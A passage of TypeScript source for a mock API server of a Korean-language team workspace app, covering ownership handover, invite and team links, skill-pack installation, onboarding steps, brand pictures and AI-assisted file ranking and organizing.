      for (const ref of c.body.end as { kind: HandoverConnection['kind']; id: string }[]) {
        const conn = h.connections.find((x) => x.owner === c.user.id && x.kind === ref.kind && x.id === ref.id)
        if (!conn) { ended.push({ kind: ref.kind, id: ref.id, label: '', result: 'gone' }); continue }
        const failed = conn.id.startsWith('fail')
        if (!failed) h.connections = h.connections.filter((x) => x !== conn)
        ended.push({ kind: conn.kind, id: conn.id, label: conn.label, result: failed ? 'failed' : 'ended', ...(conn.kind === 'drive_share' && !failed ? { revoke: 'revoked' as const } : {}) })
      }
      // every flag goes: the open lead invite is revoked, a used one loses its flag, the card goes
      this.invites = this.invites.filter((i) => !(i.leadFor && !i.usedAt))
      for (const i of this.invites) if (i.leadFor) { i.leadFor = null; delete i.leadBy }
      h.card = null
      const counts = { teamAi: ended.filter((x) => x.result === 'ended' && x.kind === 'team_ai').length, driveShares: ended.filter((x) => x.result === 'ended' && x.kind === 'drive_share').length, failed: ended.filter((x) => x.result === 'failed').length }
      const told = { fromId: c.user.id, toId: u.id, fromName: c.user.name, toName: u.name, ended: counts }
      this.note(u.id, { kind: 'transferred', me: 'to', ...told })
      this.note(c.user.id, { kind: 'transferred', me: 'from', ...told })
      for (const a of this.users) if (a.role === 'admin' && a.id !== c.user.id && a.status === 'active') this.note(a.id, { kind: 'transferred', me: 'other', ...told })
      this.publish({ type: 'notice', data: { level: 'info', code: 'owner_changed', message: `팀장이 ${u.name}님으로 바뀌었어요` } })
      return { ok: true as const, ended }
    },
    handoverState: (c) => this.handoverStateOf(c.user),
    // what a transfer could not end (the server's retry and the new owner's [끊기]): the mock ends nothing at a transfer it
    // could not, so there is never anything left
    endPendingConnections: (c) => {
      if (c.user.role !== 'owner') fail('forbidden', 403)
      return { ended: [], pending: 0 }
    },
    dismissLeadCard: (c) => {
      const k = this.handover.card
      if (k && k.inviteId === c.body.inviteId && k.by === c.user.id) k.dismissed = true
      return { ok: true as const }
    },
    createResetLink: (c) => {
      const u = this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (u.role === 'owner') fail('forbidden', 403)
      const token = 'rst' + uuidv7().replace(/-/g, '')
      const expiresAt = new Date(Date.now() + 24 * 3600_000).toISOString()
      // only the newest link of a person works
      for (const [k, l] of this.resetLinks) if (l.userId === u.id) this.resetLinks.delete(k)
      this.resetLinks.set(token, { userId: u.id, expiresAt, usedAt: null })
      return { token, url: `/reset-password/${token}`, expiresAt }
    },
    // a guest link's project by name (server/src/auth/accounts.ts toInvite; never a room's)
    // a guest link names its project or room (server/src/auth/accounts.ts toInvite)
    listInvites: () => ({ items: this.invites.map(({ token: _t, ...i }) => ((pl) => (pl ? { ...i, guestPlace: { ...pl, name: this.guestPlaceNamed(pl)?.name ?? '' } } : i))((i as { guestPlace?: { kind: 'room' | 'project'; id: string } }).guestPlace)) }),
    createInvite: (c) => {
      const token = 'inv' + uuidv7().replace(/-/g, '')
      // 이 사람이 팀장이에요: the owner only; a member in the team group for 72 hours; the open lead invite before it stops
      // working (and a card of someone who joined with an older one goes)
      const lead: string | undefined = c.body.leadFor
      let replacedLead = false
      if (lead !== undefined) {
        if (c.user.role !== 'owner') fail('forbidden', 403)
        if (c.body.role === 'admin') fail('validation', 400)
        if (!this.handover.flag) throw new Fail('conflict', 409, undefined, undefined, { reason: 'lead_not_offered' })
        replacedLead = this.invites.some((i) => i.leadFor && !i.usedAt)
        this.invites = this.invites.filter((i) => !(i.leadFor && !i.usedAt))
        this.handover.card = null
      }
      const hours = lead !== undefined ? 72 : (c.body.expiresInHours ?? 72)
      const i = { id: uuidv7(), role: lead !== undefined ? 'member' as const : c.body.role ?? 'member', groupIds: lead !== undefined ? (this.welcome?.teamGroup ? [this.welcome.teamGroup.id] : []) : c.body.groupIds ?? [], createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), expiresAt: new Date(Date.now() + hours * 3600_000).toISOString(), usedAt: null, usedBy: null, leadFor: lead ?? null, ...(lead !== undefined ? { leadBy: c.user.id } : {}), token }
      this.invites.push(i)
      const { token: _t, leadBy: _b, ...invite } = i as typeof i & { leadBy?: string }
      return { status: 201, body: { invite, token, url: `/invite/${token}`, ...(lead !== undefined ? { replacedLead } : {}) } }
    },
    revokeInvite: (c) => {
      // a lead invite is the owner's to revoke
      if (c.user.role !== 'owner' && this.invites.some((i) => i.id === c.params.id && i.leadFor)) fail('forbidden', 403)
      this.invites = this.invites.filter((i) => i.id !== c.params.id)
      return undefined
    },
    // the team invite link, like server/src/auth/team-links.ts (no plan: no seat limit, 20 uses by default)
    getTeamLink: (c) => this.teamLinkResponse(c.req, c.user),
    createTeamLink: (c) => {
      if (this.teamLink) this.revokedTeamLinks.add(this.teamLink.token)
      const token = 'tl' + uuidv7().replace(/-/g, '')
      this.teamLink = { id: uuidv7(), token, groupIds: c.body.groupIds ?? [], skillPath: c.body.skillPath ?? null, maxUses: c.body.maxUses ?? 20, uses: 0, createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), expiresAt: new Date(Date.now() + (c.body.expiresInDays ?? 14) * 86_400_000).toISOString() }
      return { status: 201, body: this.teamLinkResponse(c.req, c.user) }
    },
    // like the server: the open link's skill changes and groups are added or replaced (`groupIds`); its address stays
    updateTeamLink: (c) => {
      const l = this.teamLink
      if (!l || l.uses >= l.maxUses) fail('not_found', 404)
      const b = c.body as { skillPath?: string | null; addGroupIds?: string[]; groupIds?: string[] }
      if ((b.addGroupIds ?? []).some((g) => !this.groups.some((x) => x.id === g))) fail('validation', 400, '없는 부서가 들어 있어요.', { 'body.addGroupIds': 'unknown group' })
      if ((b.groupIds ?? []).some((g) => !this.groups.some((x) => x.id === g))) fail('validation', 400, '없는 부서가 들어 있어요.', { 'body.groupIds': 'unknown group' })
      if (b.skillPath !== undefined) l!.skillPath = b.skillPath
      l!.groupIds = [...new Set([...(b.groupIds ?? l!.groupIds), ...(b.addGroupIds ?? [])])]
      if (b.groupIds) l!.groupsChosen = true
      return this.teamLinkResponse(c.req, c.user)
    },
    revokeTeamLink: () => {
      if (!this.teamLink) fail('not_found', 404)
      this.revokedTeamLinks.add(this.teamLink!.token)
      this.teamLink = null
      return undefined
    },
    teamLinkInfo: (c) => {
      const l = this.teamLink?.token === c.body.token ? this.teamLink : null
      if (!l && this.revokedTeamLinks.has(c.body.token)) return { teamName: this.settings.teamName, valid: false, problem: 'revoked', expiresAt: now(), skillName: null }
      if (!l) fail('not_found', 404)
      const problem = l!.uses >= l!.maxUses ? 'used_up' : null
      const skill = l!.skillPath ? this.teamLinkSkill(l!.skillPath) : null
      return { teamName: this.settings.teamName, valid: !problem, problem, expiresAt: l!.expiresAt, skillName: skill?.name ?? null, skillTitle: skill?.title ?? null, ...(!problem && this.googleLogin.client === 'here' ? { googleSignUp: true as const } : {}) }
    },
    // Join with Google from the team link: a join's checks, then Google (server/src/auth/google-signup.ts)
    startGoogleJoin: (c) => {
      const l = this.teamLink?.token === c.body.token ? this.teamLink : null
      if (!l) fail('not_found', 404)
      if (l!.uses >= l!.maxUses) fail('gone', 410, '이 링크로 들어올 수 있는 인원이 다 찼어요. 링크를 보낸 분께 새 링크를 부탁해 주세요.')
      const username = c.body.username
      if (username && this.users.some((u) => u.username.toLowerCase() === username.toLowerCase())) fail('conflict', 409, '이미 쓰고 있는 아이디예요.', { 'body.username': 'taken' })
      return this.googleStart(c.req, 'join', null, '/join', { kind: 'link', token: c.body.token, username: username ?? null, name: c.body.name ?? null, locale: c.body.locale ?? null })
    },
    joinTeamLink: (c) => {
      const l = this.teamLink?.token === c.body.token ? this.teamLink : null
      if (!l && !this.revokedTeamLinks.has(c.body.token)) fail('not_found', 404)
      if (!l) fail('gone', 410, '더 이상 쓰지 않는 초대 링크예요. 링크를 보낸 분께 새 링크를 부탁해 주세요.')
      if (l!.uses >= l!.maxUses) fail('gone', 410, '이 링크로 들어올 수 있는 인원이 다 찼어요. 링크를 보낸 분께 새 링크를 부탁해 주세요.')
      if (this.users.some((u) => u.username.toLowerCase() === c.body.username.toLowerCase())) fail('conflict', 409, '이미 쓰고 있는 아이디예요.', { 'body.username': 'taken' })
      const u = this.addUser({ id: c.body.username.toLowerCase(), username: c.body.username, name: c.body.name, role: 'member', groupIds: l!.groupIds, localeChoice: c.body.locale ?? null }, c.body.password)
      l!.uses++
      // Home, whatever skill the link names (docs/DECISIONS.md "A new member lands on Home")
      return { status: 201, cookie: this.startSession(u), body: { me: this.me(u, ''), next: null } }
    },
    // onboarding A, B, D: the scripted AI answers everyone, there is no company profile yet
    // (the composer's "no AI" line, Admin › AI connections and the skill forms ask for these on their own)
    // a guest: AI off by default (none), their own sign-in still to make (own), or a team AI account (team)
    getAiAccess: (c) => {
      const g = this.guests.get(c.user.id)
      // (own: usable once they have a connection of their own, as credentials/resolve.ts reads it for a guest)
      if (g) return { usable: g.ai.mode === 'team' || (g.ai.mode === 'own' && this.credentials.some((x) => x.owner?.id === c.user.id && !x.disabled)), action: g.ai.mode === 'own' ? 'connect_own' : 'ask_owner', requested: false }
      return { usable: true, action: c.user.role === 'owner' ? 'connect_team' : 'ask_owner', requested: false, notReadyTold: this.notReadyTold.has(c.user.id) }
    },
    requestAiAccess: () => fail('forbidden', 403, '이미 AI를 쓸 수 있어요.'),
    // "Trina isn't ready yet": a member tells the owner and admins (the server sends one notice an hour; here nothing is
    // sent, only who told is kept, so "Told" survives a reload like on the server)
    tellAiNotReady: (c) => {
      if (c.user.role === 'owner' || c.user.role === 'admin') fail('forbidden', 403, '지금은 알릴 필요가 없어요.')
      const already = this.notReadyTold.has(c.user.id)
      this.notReadyTold.add(c.user.id)
      return { told: true as const, already }
    },
    getCompanyProfile: () => ({ profile: this.companyProfile }),
    // the kept skills (server/src/onboarding/skill-packs.ts skillPackCatalog, short): every one in CATALOG's order, the
    // text and example in the team's language (Korean, else English), the name and one line in the viewer's (Korean, else
    // English), whether the team has it (its path, or a team skill of its name), its example (the server's own,
    // packExample, unless a test set one)
    listSkillPacks: (c) => {
      if (this.packsFail) fail('internal', 500, '지금은 불러오지 못했어요')
      const ko = this.settings.defaultLocale === 'ko'
      const viewerKo = (c.user.localeChoice ?? this.settings.defaultLocale) === 'ko'
      const team = this.skillsFor(c.user).filter((x) => x.path.startsWith('skills/'))
      return {
        profile: !!this.companyProfile,
        skills: PACK_CATALOG.map((k) => {
          const path = `skills/${k.pack}/${k.name}/SKILL.md`
          return {
            pack: k.pack, name: k.name, path, title: viewerKo ? k.ko : k.en, description: viewerKo ? k.lineKo : k.lineEn,
            inTeam: this.files.has(path) || team.some((x) => x.name.toLowerCase() === k.name), visual: k.visual, onboarding: k.onboarding,
            example: Object.hasOwn(this.packExamples, k.name) ? this.packExamples[k.name] ?? null : packExample(ko ? 'ko' : 'en', k.name, this.settings.defaultLocale), locale: ko ? 'ko' : 'en',
            source: packSource(k, ko),
          }
        }),
      }
    },
    // what the team prepared, as the caller (server/src/skills/examples.ts teamPrepared, short; docs/DECISIONS.md "W6.3"):
    // their team and group skills (the landing skill first, then the kept ones at their pack path with their example,
    // then the others), the team group folder's documents (all levels down, at most 100, without the brand folder, the
    // group's skills, dot and system files; null for a member outside the team group: the server's group rule), whether
    // they sent a team skill's "/<name>", whether a company profile is saved. /__test/prepared-fail: the read fails
    skillExamples: (c) => {
      if (this.preparedFail) fail('internal', 500, '지금은 불러오지 못했어요')
      const ko = this.settings.defaultLocale === 'ko'
      const mine = this.skillsFor(c.user).filter((x) => !x.personal)
      const kept = ['humanizer', 'meeting-notes', 'team-report', 'customer-reply', 'contract-review', 'card-news', 'promo-video', 'intro-deck'].flatMap((name) => {
        const k = PACK_CATALOG.find((x) => x.name === name)!
        const s = mine.find((x) => x.path === `skills/${k.pack}/${k.name}/SKILL.md`)
        if (!s) return []
        // the example in the viewer's own language when there is one (routes/memories.ts inViewerLanguage)
        const example = Object.hasOwn(this.packExamples, k.name) ? this.packExamples[k.name] ?? undefined : viewerExample(c.user.localeChoice ?? this.settings.defaultLocale, k.name, ko ? 'ko' : 'en', this.settings.defaultLocale) ?? undefined
        const source = packSource(k, ko)
        return [{ path: s.path, name: s.name, title: s.title ?? s.name, summary: c.user.locale === 'ko' ? k.lineKo : k.lineEn, ...(example ? { example, locale: ko ? 'ko' as const : 'en' as const } : {}), source }]
      })
      const others = mine.filter((x) => !kept.some((k) => k.path === x.path)).map((x) => ({ path: x.path, name: x.name, title: x.title ?? x.name, summary: x.description.split('\n')[0]!.slice(0, 200) }))
      const shared = this.welcome?.shared?.landing ?? null
      const landing = shared && mine.some((x) => x.path === shared) ? shared : null
      const all = [...kept, ...others]
      const skills = landing ? [...all.filter((x) => x.path === landing), ...all.filter((x) => x.path !== landing)] : all
      const tg = this.welcome?.teamGroup ?? null
      // the team's home: shared/ (everyone) since docs/DECISIONS.md "Team folder basics", else the team group's folder
      const home = tg ? tg.home ?? tg.folder : null
      const inGroup = !!tg && (!!tg.home || c.user.role !== 'member' || c.user.groupIds.includes(tg.id) || !!this.groups.find((g) => g.id === tg.id)?.memberIds.includes(c.user.id))
      let teamFolder: { path: string; files: number; more: boolean; without: string[] } | null = null
      if (tg && home && inGroup && this.files.get(home)?.type === 'folder' && this.access(home, c.user) !== 'none') {
        const skip = [tg.brandFolder ?? `${home}/브랜드`, ...(tg.home ? [] : [`${home}/skills`])]
        const system = /^(\.|~\$)|^(thumbs\.db|desktop\.ini)$/i
        const docs = [...this.files.entries()].filter(([p, n]) => n.type === 'file' && p.startsWith(`${home}/`) && !skip.some((k) => p === k || p.startsWith(`${k}/`))
          && !p.slice(home.length + 1).split('/').some((seg) => system.test(seg)) && this.access(p, c.user) !== 'none').length
        teamFolder = { path: home, files: Math.min(docs, 100), more: docs > 100, without: skip.map((k) => k.slice(home.length + 1)) }
      }
      const teamNames = mine.filter((x) => x.path.startsWith('skills/')).map((x) => x.name.toLowerCase())
      const ran = (text: string) => { const t = text.trim().toLowerCase(); return teamNames.some((n) => t === `/${n}` || t.startsWith(`/${n} `) || t.startsWith(`/${n}\n`)) }
      const ranTeamSkill = this.messages.some((m) => m.role === 'user' && m.author?.id === c.user.id && ran(m.content))
      return { skills, teamFolder, landing, ranTeamSkill, hasProfile: !!this.companyProfile }
    },
    // the skills a person checked (server: installSkillPack with `skills`): written when free, `blocked` with the other
    // path when a team skill elsewhere has the name; an owner's install marks 내 스킬 done (routes/onboarding-packs.ts)
    installSkillPack: (c) => {
      if (this.packInstallFails > 0) { this.packInstallFails--; fail('internal', 500, '지금은 넣지 못했어요') }
      const id = c.params.id as 'general' | 'work'
      const all = PACK_CATALOG.filter((k) => k.pack === id)
      if (!all.length) fail('not_found', 404)
      const names: string[] = (c.body as { skills?: string[] }).skills ?? all.map((k) => k.name)
      const ko = this.settings.defaultLocale === 'ko'
      const at = now()
      // a name not in the pack is refused before anything is written (server: installSkillPack)
      const unknown = names.find((name) => !all.some((x) => x.name === name))
      if (unknown !== undefined) fail('validation', 400, `${unknown}: 이 묶음의 스킬이 아니에요`)
      const skills = names.map((name) => {
        const k = all.find((x) => x.name === name)!
        const path = `skills/${id}/${name}/SKILL.md`
        if (this.files.has(path)) return { name, path, status: 'present' as const }
        const other = this.skillsFor(c.user).find((x) => x.path.startsWith('skills/') && x.name.toLowerCase() === name)
        if (other) return { name, path, status: 'blocked' as const, sameNameAs: other.path }
        for (const d of [`skills/${id}`, `skills/${id}/${name}`]) this.files.set(d, this.files.get(d) ?? { type: 'folder', mtime: at })
        this.putFile(path, name === 'card-news' ? CARDNEWS_TEXT : name === 'promo-video' ? PROMO_TEXT : name === 'intro-deck' ? DECK_TEXT : `---\nname: ${name}\ndescription: ${ko ? k.ko : k.en}\nmetadata:\n  title: ${ko ? k.ko : k.en}\n---\n# ${ko ? k.ko : k.en}\n`)
        return { name, path, status: 'created' as const }
      })
      if (this.welcome && !this.welcome.finishedAt && c.user.role === 'owner' && skills.some((x) => x.status !== 'blocked')) {
        this.welcome = this.welcomeSaved({ ...this.welcome, steps: { ...this.welcome.steps, skills: 'done' } }, at)
      }
      return { pack: id, locale: ko ? 'ko' : 'en', skills }
    },
    saveCompanyProfile: (c) => (this.companyProfile = { ...(c.body as import('@mycel/shared/api').CompanyProfileInput), updatedAt: now() }),
    // the website reading (server/src/onboarding/draft.ts, short): running for its first read, then a draft made from the
    // team's name; like the server, its chat is not in the chat list (server/src/chat/internal-chats.ts)
    startProfileDraft: (c) => {
      const b = c.body as import('@mycel/shared/api').StartProfileDraft
      const website = b.website ? normalizeWebsite(b.website) ?? '' : ''
      const id = uuidv7()
      this.profileDrafts.set(id, { userId: c.user.id, website, reads: 0 })
      return { status: 201, body: { chatId: id, website, site: website ? new URL(website).host.replace(/^www\./, '') : null } }
    },
    getProfileDraft: (c) => {
      const d = this.profileDrafts.get(c.params.chatId)
      if (!d || d.userId !== c.user.id) fail('not_found', 404)
      const base = { website: d!.website, error: null, steps: [], writing: false, assets: { images: 0, logo: false, colors: ['#1b6e3a'] } }
      if (++d!.reads < 2) return { ...base, status: 'running', draft: null, writing: true }
      const team = this.settings.teamName
      return { ...base, status: 'done', draft: { website: d!.website, name: team, oneLine: `${team}는 조용한 책상 선풍기를 만들어요`, products: '책상 선풍기', audience: '작은 사무실', tone: ['친근한'], avoid: '',
        sources: d!.website ? [{ field: 'oneLine', url: d!.website, excerpt: '조용한 책상 선풍기' }] : [] } }
    },
    // the welcome steps (server/src/onboarding/welcome.ts, the same rules in short): one record, the general pack once
    getWelcome: () => ({ progress: this.welcome }),
    // an invited person's welcome card (shared/src/api/member-welcome.ts): none by default; Hide ends it, Ask marks its row
    // an admin's "팀 파일 정리하기" row goes once a folder plan was applied (server/src/onboarding/member-welcome.ts)
    // the desktop app's optional files row: a file in the caller's My files › From this computer (looked at on every read)
    getMemberWelcome: (c) => this.memberWelcomeAnswer(c.user.id, c.user.role),
    updateMemberWelcome: (c) => {
      if (c.body.hide) { if (this.memberWelcome && !this.memberWelcome.allSet) this.memberWelcomeHidden = this.memberWelcome; this.memberWelcome = null }
      else if (c.body.show && this.memberWelcomeHidden) { this.memberWelcome = this.memberWelcomeHidden; this.memberWelcomeHidden = null }
      // "Show the welcome tour again" (Settings › Profile, QA #75): the card back any time; the mock brings back the one it
      // has (hidden or shown), never makes a new one
      else if (c.body.again) { this.memberWelcome = this.memberWelcomeHidden ?? this.memberWelcome; this.memberWelcomeHidden = null }
      if (c.body.asked && this.memberWelcome) this.memberWelcome = { ...this.memberWelcome, steps: { ...this.memberWelcome.steps, asked: true } }
      if (c.body.tools && this.memberWelcome) this.memberWelcome = { ...this.memberWelcome, steps: { ...this.memberWelcome.steps, tools: true } }
      return this.memberWelcomeAnswer(c.user.id, c.user.role)
    },
    updateWelcome: (c) => {
      const at = now()
      const p: WelcomeProgress = this.welcome ?? { startedAt: at, updatedAt: at, teamType: null, steps: { profile: null, result: null, skills: null, files: null, tools: null, invite: null }, resultChatId: null, inviteShownAt: null, site: null, dismissedAt: null, finishedAt: null }
      const b = c.body as import('@mycel/shared/api').WelcomeUpdate
      if (b.resultChatId !== undefined) {
        if (!this.chats.some((x) => x.id === b.resultChatId)) fail('not_found', 404)
        // the deck's chat counts once it holds a message (server: welcome.ts)
        if (this.messages.some((m) => m.chatId === b.resultChatId)) p.resultChatId = b.resultChatId
      }
      if (b.teamType) p.teamType = b.teamType
      if (b.step) {
        if (b.step.state === 'done' || p.steps[b.step.id] !== 'done') p.steps[b.step.id] = b.step.state
        if (b.step.id === 'skills') delete p.skillsLater
      }
      // 내 스킬 put off on a phone (docs/DECISIONS.md "SK"); the invite's landing skill among the shared ones
      if (b.skillsLater && !b.step && p.steps.skills !== 'done') { p.steps.skills = 'skipped'; p.skillsLater = true }
      if (b.landing !== undefined) {
        if (!p.shared?.skills.some((x) => x.path === b.landing)) fail('validation', 400)
        p.shared = { ...p.shared!, landing: b.landing }
      }
      if (b.inviteShown && !p.inviteShownAt) p.inviteShownAt = at
      if (b.doneShown && !p.doneShownAt) p.doneShownAt = at
      if (b.site) p.site = b.site
      if (b.dismissed !== undefined) p.dismissedAt = b.dismissed ? (p.dismissedAt ?? at) : null
      // "자료 없이 해 볼게요": the result and the invite put off, the steps finished
      if (b.finish) {
        if (p.steps.result !== 'done') p.steps.result = 'skipped'
        p.steps.tools ??= 'skipped'
        p.steps.invite ??= 'skipped'
        p.finishedAt ??= at
      }
      this.welcome = this.welcomeSaved(p, at)
      return { progress: this.welcome }
    },
    // every team's start (server/src/onboarding/welcome.ts): no pack (docs/DECISIONS.md "W6": the record with no paths),
    // and the team's group (named after the team, the owner in it) with groups/<name>/, once; the meeting notes and brand
    // folders in shared/ (`home`, docs/DECISIONS.md "Team folder basics"); a row recorded before keeps them in the group's
    setupWelcomeTeam: (c) => {
      const at = now()
      const p = (this.handlers.updateWelcome!({ ...c, body: {} }) as { progress: WelcomeProgress }).progress
      p.general ??= { at }
      if (!p.teamGroup) {
        // like server/src/onboarding/welcome.ts: a group these steps did not make is never taken over ("Acme 2")
        const team = this.settings.teamName
        const taken = (n: string) => this.groups.some((x) => x.name.toLowerCase() === n.toLowerCase())
        const name = !taken(team) ? team : [2, 3, 4, 5, 6, 7, 8, 9].map((n) => `${team} ${n}`).find((n) => !taken(n)) ?? `${team} ${Date.now()}`
        const g = (this.handlers.createGroup!({ ...c, body: { name, memberIds: [c.user.id] } }) as { body: Group }).body
        const folder = `groups/${g.name}`
        const notesFolder = `shared/${NOTES_FOLDER[this.settings.defaultLocale as keyof typeof NOTES_FOLDER] ?? NOTES_FOLDER.en}`
        for (const d of ['groups', folder, 'shared', notesFolder]) this.files.set(d, this.files.get(d) ?? { type: 'folder', mtime: at })
        p.teamGroup = { id: g.id, name: g.name, folder, notesFolder, home: 'shared' }
      }
      // the brand folder (docs/DECISIONS.md "N"), also for a group recorded before it
      if (!p.teamGroup.brandFolder) {
        const brandFolder = `${p.teamGroup.home ?? p.teamGroup.folder}/${this.localized(BRAND_FOLDER)}`
        this.files.set(brandFolder, this.files.get(brandFolder) ?? { type: 'folder', mtime: at })
        p.teamGroup = { ...p.teamGroup, brandFolder }
      }
      p.updatedAt = at
      return { progress: p, install: null, outcome: 'already' as const }
    },
    // 회사 소개's brand materials (server/src/onboarding/welcome-result.ts placeBrand, short): the team's start when it is
    // missing, the brand images folder, and 회사 소개.md unless the owner gave intro files (one there is kept); no chat,
    // no skill. The mock collects no website images (images: []).
    welcomeBrand: (c) => {
      const at = now()
      if (!this.welcome?.teamGroup?.brandFolder) this.handlers.setupWelcomeTeam!({ ...c, body: {} })
      const p = this.welcome!
      const g = p.teamGroup!
      const files = (c.body as import('@mycel/shared/api').WelcomeBrand).files
      for (const f of files) if (this.files.get(f)?.type !== 'file' || !f.startsWith(g.brandFolder! + '/')) fail('not_found', 404)
      const imagesFolder = `${g.brandFolder}/${this.localized(BRAND_IMAGES_FOLDER)}`
      this.files.set(imagesFolder, this.files.get(imagesFolder) ?? { type: 'folder', mtime: at })
      let intro: string | null = null
      if (!files.length) {
        intro = `${g.brandFolder}/회사 소개.md`
        if (!this.files.has(intro)) this.putFile(intro, `# 회사 소개\n\n${this.settings.teamName}${p.site ? ` · ${p.site}` : ''}\n`)
      }
      p.updatedAt = at
      // the website's icon as the team logo when the team has none (welcome-result.ts applySiteIcon): used once
      let teamIcon: { version: string } | null = null
      // with the team's AI (admin/team-icon-site.ts startOnboardingIconAi): pending, the icon lands a moment later
      if (this.siteIconAiMs !== null && !this.teamIcon) {
        this.siteIconAiLater(this.siteIcon, true)
        this.siteIcon = null
        return { progress: p, brandFolder: g.brandFolder!, imagesFolder, images: [], intro, teamIcon, teamIconPending: true }
      }
      if (this.siteIcon && !this.teamIcon) {
        const r = checkTeamIcon(this.siteIcon, 'image/png')
        if (r.ok) {
          this.teamIcon = { bytes: this.siteIcon, type: r.type, width: r.width, height: r.height, version: sha256Hex(this.siteIcon).slice(0, 16) }
          teamIcon = { version: this.teamIcon.version }
          this.publish(TEAM_ICON_CHANGED)
        }
      }
      this.siteIcon = null
      return { progress: p, brandFolder: g.brandFolder!, imagesFolder, images: [], intro, teamIcon }
    },
    // 회사 소개's company card (server/src/onboarding/brand-preview.ts, short): the team logo, else the staged icon, else
    // the website's logo picture; up to four pictures; stored copies only
    welcomeBrandPreview: () => {
      const v = (b: Uint8Array) => sha256Hex(b).slice(0, 16)
      const src = (n: string, b: Uint8Array) => `/api/onboarding/welcome/brand/picture?n=${n}&v=${v(b)}`
      const logo = this.teamIcon ? { src: teamIconUrl(this.teamIcon.version), from: 'team' as const }
        : this.siteIcon ? { src: src('icon', this.siteIcon), from: 'site' as const }
        : this.brandLogoPicture ? { src: src('1', this.brandLogoPicture), from: 'site' as const } : null
      const photos = this.brandPhotos.slice(0, 4).flatMap((b, i) => { const info = imageInfo(b); return info ? [{ src: src(String(i + 2), b), width: info.width, height: info.height }] : [] })
      return { logo, setsTeamLogo: !this.teamIcon && !!this.siteIcon, photos }
    },
    welcomeBrandPicture: (c) => {
      const site = c.req.headers.get('sec-fetch-site')
      if (site !== null && site !== 'same-origin') fail('forbidden', 403, undefined, undefined, { reason: 'cross_site' })
      const n = String(c.query.n)
      const bytes = n === 'icon' ? this.siteIcon : n === '1' ? this.brandLogoPicture : this.brandPhotos[Number(n) - 2] ?? null
      const info = bytes ? imageInfo(bytes) : null
      if (!bytes || !info) return fail('not_found', 404)
      return new Response(bytes as unknown as BodyInit, { headers: { 'content-type': info.type, 'cache-control': 'private, no-cache', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; sandbox" } })
    },
    // 팀 파일's AI picks (server/src/onboarding/file-rank.ts, short): a file whose name says what it is, best first;
    // owners and admins only
    rankTeamFiles: async (c) => {
      if (c.user.role === 'member') fail('forbidden', 403)
      const entries = c.body.entries as { id: string; name: string; path: string }[]
      this.fileRankCalls.push({ entries })
      if (this.fileRank.delayMs) await new Promise((done) => setTimeout(done, this.fileRank.delayMs))
      if (this.fileRank.ai !== 'done') return { ai: this.fileRank.ai, picks: [] }
      const WORDS: [RegExp, string][] = [[/양식|서식|템플릿|template/i, 'form'], [/소개/, 'intro'], [/회의록/, 'minutes'], [/보고/, 'report'], [/규정|정책/, 'policy'], [/로고|브랜드/, 'brand'], [/매뉴얼|교육|가이드/, 'training'], [/제안/, 'proposal']]
      const picks = entries.flatMap((e) => { const w = WORDS.find(([re]) => re.test(e.name)); return w ? [{ id: e.id, reason: w[1] }] : [] })
      return { ai: 'done', picks }
    },
    // Find work files on this computer, part 4: the company's words (the team's name, a work domain, the people)
    companyWords: () => ({ names: [this.settings.teamName], domains: ['acme.example'], people: this.users.map((u) => u.name).filter(Boolean) }),
    // Find work files on this computer: the same pick for the caller's own folder, anyone but guests (English names too)
    rankOwnFiles: async (c) => {
      const entries = c.body.entries as { id: string; name: string; path: string }[]
      this.fileRankCalls.push({ entries, own: true })
      if (this.fileRank.delayMs) await new Promise((done) => setTimeout(done, this.fileRank.delayMs))
      if (this.fileRank.ai !== 'done') return { ai: this.fileRank.ai, picks: [] }
      const WORDS: [RegExp, string][] = [[/양식|template|form/i, 'form'], [/소개|intro/i, 'intro'], [/회의록|minutes/i, 'minutes'], [/보고|report/i, 'report'], [/policy|규정/i, 'policy'], [/brand|logo/i, 'brand'], [/proposal|제안/i, 'proposal']]
      const picks = entries.flatMap((e) => { const w = WORDS.find(([re]) => re.test(e.name)); return w ? [{ id: e.id, reason: w[1] }] : [] })
      return { ai: 'done', picks }
    },
    // the setup's folder plan (server/src/onboarding/files-organize.ts, short): owners and admins; the plan is the shared
    // organizePlan over the name rules (the AI's folders are the kinds' folders here), a project when a test sets one
    startOrganize: (c) => {
      if (c.user.role === 'member') fail('forbidden', 403)
      const paths = (c.body.paths as string[]).filter((p) => p.startsWith('shared/') && this.files.get(p)?.type === 'file')
      this.organizeCalls.push({ paths })
      const id = uuidv7()
      const total = Math.min(paths.length, ORGANIZE_LIMITS.read)
      this.organizeJobs.set(id, { userId: c.user.id, paths, read: 0, total, plan: null })
      return { id, total }
    },
    organizeStatus: (c) => {
      const j = this.organizeJobs.get(c.params.id)
      if (!j || j.userId !== c.user.id) fail('not_found', 404)
      if (j!.read < j!.total) { j!.read++; return { state: 'reading', read: j!.read, total: j!.total, plan: null } }
      if (!j!.plan) {
        const existing = [...this.files.entries()].filter(([p, v]) => v.type === 'folder' && /^shared\/[^/]+$/.test(p)).map(([p]) => p.slice(7))
        const locale = (this.settings.defaultLocale as Locale) ?? 'ko'
        const m = this.organize.project ? new RegExp(this.organize.project.match) : null
        const ai: AiOrganize | null = this.organize.ai !== 'done' ? null : {
          files: new Map(j!.paths.slice(0, ORGANIZE_LIMITS.read).map((p) => { const r = nameReason(p.slice(p.lastIndexOf('/') + 1)); return [p, { folder: r ? REASON_FOLDER[r][locale] : null, reason: r, form: r === 'form' }] })),
          project: m && this.organize.project ? { name: this.organize.project.name, paths: j!.paths.filter((p) => m.test(p)) } : null,
        }
        const made = organizePlan({ paths: j!.paths, existing, locale, ai })
        // a form whose name holds a company's name is a filled-in copy (the server's specifics, short: a company mark)
        j!.plan = { ai: this.organize.ai, existing, ...made, rows: made.rows.map((r) => (r.form && /㈜|\(주\)|주식회사/.test(r.path) ? { ...r, form: false } : r)) }
        return { state: 'thinking', read: j!.read, total: j!.total, plan: null }
      }
      return { state: 'done', read: j!.read, total: j!.total, plan: j!.plan }
    },
    applyOrganize: (c) => {
      if (c.user.role === 'member') fail('forbidden', 403)
      // bound to the caller's plan; the same plan again answers the first result
      const job = this.organizeJobs.get(c.body.id as string)
      if (!job || job.userId !== c.user.id || !job.plan) return fail('not_found', 404)
      if (job.applied) return job.applied
      const moved: { from: string; to: string }[] = []
      const failed: string[] = []
      for (const m of c.body.moves as { from: string; folder: string }[]) {
